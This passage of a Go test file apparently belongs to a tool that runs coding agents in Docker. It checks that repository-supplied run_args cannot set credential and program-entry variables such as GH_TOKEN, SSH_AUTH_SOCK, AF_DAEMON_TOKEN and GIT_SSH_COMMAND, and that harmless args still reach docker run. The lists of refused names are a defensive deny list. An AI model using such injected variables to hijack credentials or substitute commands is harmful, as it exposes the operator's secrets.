	for _, agent := range accountProgramCredentialAgents {
		denied := accountDockerDeniedNames(agent)
		for _, name := range sharedCredentialNamesForTest() {
			require.NotContainsf(t, denied, name,
				"agent %q: shared-credential name %q must NOT be in accountDockerDeniedNames", agent, name)
			reason, ok := accountDockerSharedCredentialReason(name)
			require.Truef(t, ok, "agent %q: accountDockerSharedCredentialReason must refuse %q", agent, name)
			require.Contains(t, reason, "substitute",
				"agent %q: %q must get the identity-substitution because-clause", agent, name)
		}
	}
}

// TestDockerAccountRunArgs_HarmlessRunArgsStillReachDockerRunProgramCredential
// is the no-regression guarantee end-to-end: a repo's harmless run_args must
// not be refused on the account path, and docker run must still be reached.
func TestDockerAccountRunArgs_HarmlessRunArgsStillReachDockerRunProgramCredential(t *testing.T) {
	for _, args := range [][]string{
		{"-e", "TZ=UTC"},
		{"-v", "/tmp/extra:/workspace/extra"},
	} {
		t.Run(strings.Join(args, " "), func(t *testing.T) {
			runCalled, err, _ := provisionDockerAccountImageEnv(t, tmux.ProgramCodex, args, nil, nil)
			require.True(t, runCalled, "harmless run_args must still reach docker run: %v", args)
			require.ErrorContains(t, err, "stop after docker run",
				"harmless run_args must reach docker run and stop there, not be refused: %v", args)
		})
	}
}

// TestAccountDockerRunArgs_SharedCredentialSocketRemedyNamesTheMount pins
// that SSH_AUTH_SOCK and GPG_AGENT_INFO — shared-credential entries whose
// value is a Unix socket path — get a remedy that names the socket mount,
// not just the forward. Forwarding such a name through
// session_env_passthrough alone does not expose the host socket inside the
// container, so SSH/gpg authentication still fails; the remedy must tell
// the operator to mount the host socket at the same container path too,
// exactly as the path-valued routing remedy already does.
func TestAccountDockerRunArgs_SharedCredentialSocketRemedyNamesTheMount(t *testing.T) {
	for _, name := range []string{"SSH_AUTH_SOCK", "GPG_AGENT_INFO"} {
		err := validateAccountDockerRunArgs([]string{"-e", name + "=/workspace/.x/sock"}, tmux.ProgramClaude, nil)
		require.Errorf(t, err, "shared-credential socket name %q must be refused", name)
		require.Contains(t, err.Error(), name)
		require.Contains(t, err.Error(), "session_env_passthrough",
			"the socket remedy must still name the forward channel")
		require.Contains(t, err.Error(), "mount the host socket",
			"the socket remedy must name the socket mount, not just the forward")
	}
	// A non-socket shared-credential name keeps the forward-only remedy.
	err := validateAccountDockerRunArgs([]string{"-e", "GH_TOKEN=repo-token"}, tmux.ProgramClaude, nil)
	require.Error(t, err)
	require.NotContains(t, err.Error(), "mount the host socket",
		"a non-socket shared-credential name must keep the forward-only remedy")
}

// TestAccountDockerRunArgs_BareClaimedProgramEntryAndSharedCredentialExempt
// pins the bare-claimed exemption: a repo's bare -e NAME (no =value) can
// only copy the daemon environment's own value, which is exactly what af's
// forwarding delivers. When the operator already forwards the name through
// session_env_passthrough, af emits an equivalent -e NAME, so the repo's
// bare entry is redundant and must not be refused by the newly classified
// program-entry or shared-credential checks. PATH/SHELL/routing/loader keep
// their existing bare-entry refusal, so a bare forwarded PATH or SHELL is
// still refused.
func TestAccountDockerRunArgs_BareClaimedProgramEntryAndSharedCredentialExempt(t *testing.T) {
	for _, name := range []string{"GIT_SSH", "GIT_SSH_COMMAND", "GIT_ASKPASS", "SSH_ASKPASS", "EDITOR", "VISUAL", "PAGER"} {
		err := validateAccountDockerRunArgs([]string{"-e", name}, tmux.ProgramClaude, []string{name})
		require.NoErrorf(t, err, "a bare forwarded program-entry name %q must not be refused (it copies the operator's forwarded value)", name)
	}
	for _, name := range []string{"GH_TOKEN", "GITHUB_TOKEN", "SSH_AUTH_SOCK", "SSH_AGENT_PID", "GPG_AGENT_INFO", "AF_DAEMON_TOKEN"} {
		err := validateAccountDockerRunArgs([]string{"-e", name}, tmux.ProgramClaude, []string{name})
		require.NoErrorf(t, err, "a bare forwarded shared-credential name %q must not be refused (it copies the operator's forwarded value)", name)
	}
	// A bare forwarded PATH/SHELL is still refused — the exemption is the
	// new classifications only.
	for _, name := range []string{"PATH", "SHELL"} {
		err := validateAccountDockerRunArgs([]string{"-e", name}, tmux.ProgramClaude, []string{name})
		require.Errorf(t, err, "a bare forwarded %q keeps its existing refusal (pre-dates this PR)", name)
	}
	// A bare UNCLAIMED program-entry / shared-credential name is still
	// refused — the exemption is bare+claimed only, since without a forward
	// the bare entry copies the daemon's own value rather than af's.
	for _, name := range []string{"GIT_SSH_COMMAND", "GH_TOKEN", "SSH_AUTH_SOCK"} {
		err := validateAccountDockerRunArgs([]string{"-e", name}, tmux.ProgramClaude, nil)
		require.Errorf(t, err, "a bare unclaimed %q must still be refused", name)
	}
	// A =-valued forwarded entry is still refused by the forwarded
	// override check (the repo's value would override the operator's) — the
	// exemption is bare entries only.
	for _, name := range []string{"GIT_SSH_COMMAND", "GH_TOKEN"} {
		err := validateAccountDockerRunArgs([]string{"-e", name + "=repo"}, tmux.ProgramClaude, []string{name})
		require.Errorf(t, err, "a =-valued forwarded %q must still be refused by the override check", name)
		require.Contains(t, err.Error(), "override")
	}
}
